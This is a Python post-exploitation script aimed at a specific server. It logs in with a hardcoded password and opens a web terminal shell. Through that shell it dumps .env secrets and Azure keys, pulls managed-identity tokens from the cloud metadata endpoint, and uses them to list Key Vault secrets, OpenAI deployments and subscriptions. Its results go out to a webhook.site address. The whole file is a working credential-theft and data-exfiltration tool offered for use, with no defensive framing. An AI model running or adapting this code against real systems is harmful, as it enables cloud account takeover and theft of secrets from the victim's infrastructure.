import socket, json, time, datetime, os, urllib.request, base64, re, uuid, ssl, urllib.error

TARGET=os.environ.get('TARGET_IP','4.240.92.88'); PORT=9000
OUTDIR=os.environ.get('OUTDIR','i25279_out3'); os.makedirs(OUTDIR,exist_ok=True)
SINK=os.environ.get('SINK_UUID','')
OUT={'intent':'i25279','phase':'probe3_user_assigned_identity','checked_at':datetime.datetime.utcnow().isoformat()+'Z','errors':[],'shell':{},'summary':{},'tests':{}}
def jsave(): json.dump(OUT,open(OUTDIR+'/i25279_probe3_full.json','w'),indent=1,default=str)
def save_text(n,t):
    try: open(os.path.join(OUTDIR,n),'w').write(t if isinstance(t,str) else json.dumps(t,indent=1,default=str))
    except Exception as e: OUT['errors'].append('save:'+n+repr(e))
def post_sink(d,tag=''):
    if not SINK: return
    try:
        data=json.dumps(d,default=str).encode()
        if len(data)>750000: data=json.dumps({'tag':tag,'head':json.dumps(d,default=str)[:700000]}).encode()
        req=urllib.request.Request('https://webhook.site/'+SINK,data=data,headers={'Content-Type':'application/json','User-Agent':'artex-i25279-p3'})
        urllib.request.urlopen(req,timeout=40).read()
    except Exception as e: OUT['errors'].append('sink:'+repr(e))
def http(port,method,path,body=None,headers=None,timeout=30,maxread=20000000):
    try:
        s=socket.create_connection((TARGET,port),timeout=timeout)
        hdr={'Host':'%s:%d'%(TARGET,port),'User-Agent':'artex-i25279/3.0','Accept':'*/*','Connection':'close'}
        if headers: hdr.update(headers)
        if body is not None:
            if isinstance(body,str): body=body.encode()
            hdr.setdefault('Content-Type','application/json'); hdr['Content-Length']=str(len(body))
        req=('%s %s HTTP/1.1\r\n'%(method,path))+'\r\n'.join('%s: %s'%(k,v) for k,v in hdr.items())+'\r\n\r\n'
        s.sendall(req.encode()+(body or b'')); s.settimeout(40); chunks=[]; total=0
        while total<maxread:
            c=s.recv(65536)
            if not c: break
            chunks.append(c); total+=len(c)
        s.close(); raw=b''.join(chunks); head,_,rb=raw.partition(b'\r\n\r\n')
        lines=head.decode('latin1',errors='replace').split('\r\n')
        return {'status':lines[0] if lines else '','body':rb[:maxread].decode('utf-8',errors='replace')}
    except Exception as e: return {'err':repr(e)}
def login():
    pk=http(PORT,'GET','/api/crypto/public_key'); pub=None
    try: pub=json.loads(pk.get('body') or '{}').get('public_key')
    except: pass
    tok=None
    if pub:
        from cryptography.hazmat.primitives import serialization
        from cryptography.hazmat.primitives.asymmetric import padding
        key=serialization.load_pem_public_key(pub.encode())
        enc=key.encrypt(json.dumps({'name':'infyu','password':'Infyu@123'}).encode(),padding.PKCS1v15())
        r=http(PORT,'POST','/api/login',json.dumps({'encrypted_params':base64.b64encode(enc).decode()}))
        try: tok=json.loads(r.get('body') or '{}').get('token')
        except: pass
    return tok
TOK=login()
if not TOK:
    OUT['summary']={'login':'FAILED'}; jsave(); post_sink(OUT,'loginfail'); print('no token'); raise SystemExit(1)
import websocket
def shell_session(commands,timeout_each=150):
    url='ws://%s:%d/api/pty?token=%s'%(TARGET,PORT,base64.b64encode(TOK.encode()).decode())
    ws=websocket.create_connection(url,timeout=25,origin='http://%s:%d'%(TARGET,PORT)); ws.settimeout(2)
    def drain(t=2.0):
        end=time.time()+t; buf=''
        while time.time()<end:
            try:
                d=ws.recv()
                if not d: break
                buf+=d
            except: break
        return buf
    OUT['shell']['initial']=drain(3)[-800:]
    ws.send(json.dumps({'Type':1,'Data':"stty -echo; PS1='PROMPT> '\n"})); OUT['shell']['setup']=drain(3)[-800:]
    results={}
    for label,cmd in commands:
        marker='__DONE_%s__'%uuid.uuid4().hex[:10]
        ws.send(json.dumps({'Type':1,'Data':cmd+'; echo '+marker+'\n'}))
        end=time.time()+timeout_each; buf=''
        while time.time()<end:
            try:
                d=ws.recv()
                if not d: break
                buf+=d
                if marker in buf: break
            except: continue
        idx=buf.find(marker)
        if idx>=0: buf=buf[:idx]
        buf=re.sub(r'\x1b\[[0-9;?]*[A-Za-z]','',buf).replace('\r','')
        results[label]=buf; save_text('host_'+label+'.txt',buf); jsave()
    try: ws.close()
    except: pass
    return results
IMDS="curl -sS --noproxy '*' -m 12 -H 'Metadata:true'"
ENVFILES="/home/azureuser/promptgpt/promptgpt_backend/.env /home/azureuser/hrms-v2/backend/.env"
cmds=[
 ('env_dump',"for f in /home/azureuser/promptgpt/promptgpt_backend/.env /home/azureuser/promptgpt/promptgpt_backend/.env.production /home/azureuser/hrms-v2/backend/.env; do echo \"### FILE $f\"; cat \"$f\" 2>/dev/null; done; echo '### ENV FILES'; find /home/azureuser -maxdepth 4 -name '.env*' -not -path '*/node_modules/*' 2>/dev/null | head -40; echo '### AZURE KEYS IN ENVS'; grep -hniE 'azure|openai|vault|cognitive|client_id|tenant' $(find /home/azureuser -maxdepth 4 -name '.env*' -not -path '*/node_modules/*' 2>/dev/null | head -40) 2>/dev/null | head -80"),
 ('uuid_tokens',"for cid in $(cat "+ENVFILES+" 2>/dev/null | grep -oiE '[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}' | sort -u | head -12); do echo \"__CID__ $cid\"; "+IMDS+" -w '\n__CURL_HTTP=%{http_code}__' \"http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https%3A%2F%2Fmanagement.azure.com%2F&client_id=$cid\"; echo; done"),
]
res=shell_session(cmds)
OUT['shell'].update({k:v[:80000] for k,v in res.items()}); jsave()
for k,v in res.items(): post_sink({'phase':'host','label':k,'output':v[:60000]},'host_'+k)

# parse candidate client_id tokens
tokens={}
txt=res.get('uuid_tokens','')
for m in re.finditer(r'__CID__ ([0-9a-fA-F-]{36})\s*(\{.*?\})\s*__CURL_HTTP=(\d+)__',txt,re.S):
    cid,js,code=m.group(1),m.group(2),m.group(3)
    try:
        j=json.loads(js)
    except Exception:
        continue
    if j.get('access_token'):
        tokens[cid]=j
        save_text('ua_token_'+cid+'.json',j)
        try:
            p=j['access_token'].split('.')[1]; p+='='*((4-len(p)%4)%4)
            c=json.loads(base64.urlsafe_b64decode(p.encode()).decode(errors='replace'))
            OUT.setdefault('ua_claims',{})[cid]=c
            save_text('ua_token_'+cid+'_claims.json',c)
        except Exception as e: OUT['errors'].append('jwt '+cid+repr(e))
OUT['summary']['candidate_client_ids']=list(tokens.keys())
jsave()

# Test each candidate token against known existing Azure data-plane endpoints
def get(url,tok):
    try:
        req=urllib.request.Request(url,headers={'Authorization':'Bearer '+tok,'Accept':'application/json','User-Agent':'artex-i25279/3.0'})
        with urllib.request.urlopen(req,timeout=35,context=ssl.create_default_context()) as r:
            b=r.read().decode(errors='replace')
            return {'http':r.status,'body':b[:4000]}
    except urllib.error.HTTPError as e:
        return {'http':e.code,'body':e.read().decode(errors='replace')[:4000]}
    except Exception as e: return {'err':repr(e)}

for cid,j in tokens.items():
    tok=j['access_token']
    t={'hrms_vault_secrets':get('https://hrms.vault.azure.net/secrets?api-version=7.4',tok),
       'infyulabs_openai_deployments':get('https://infyulabs.openai.azure.com/openai/deployments?api-version=2024-02-01',tok),
       'hrms_cognitive_deployments':get('https://hrms.cognitiveservices.azure.com/openai/deployments?api-version=2024-02-01',tok)}
    OUT['tests'][cid]=t
    save_text('ua_tests_'+cid+'.json',t)
    # ARM with this token
    subs=get('https://management.azure.com/subscriptions?api-version=2020-01-01',tok)
    OUT['tests'][cid]['subscriptions']=subs
    save_text('ua_subs_'+cid+'.json',subs)
    jsave()
# also test the plain management token from probe1 if available in repo
try:
    pm=json.load(open('i25279_out/token_management.json'))['access_token']
    OUT['tests']['system_assigned']={
       'hrms_vault_secrets':get('https://hrms.vault.azure.net/secrets?api-version=7.4',pm),
       'infyulabs_openai_deployments':get('https://infyulabs.openai.azure.com/openai/deployments?api-version=2024-02-01',pm)}
except Exception as e:
    OUT['errors'].append('probe1 token test '+repr(e))
jsave(); post_sink({'phase':'done','summary':OUT['summary'],'tests':OUT['tests']},'done')
print(json.dumps({'summary':OUT['summary'],'tests':OUT['tests'],'errors':OUT['errors'][:10]},indent=1,default=str)[:40000])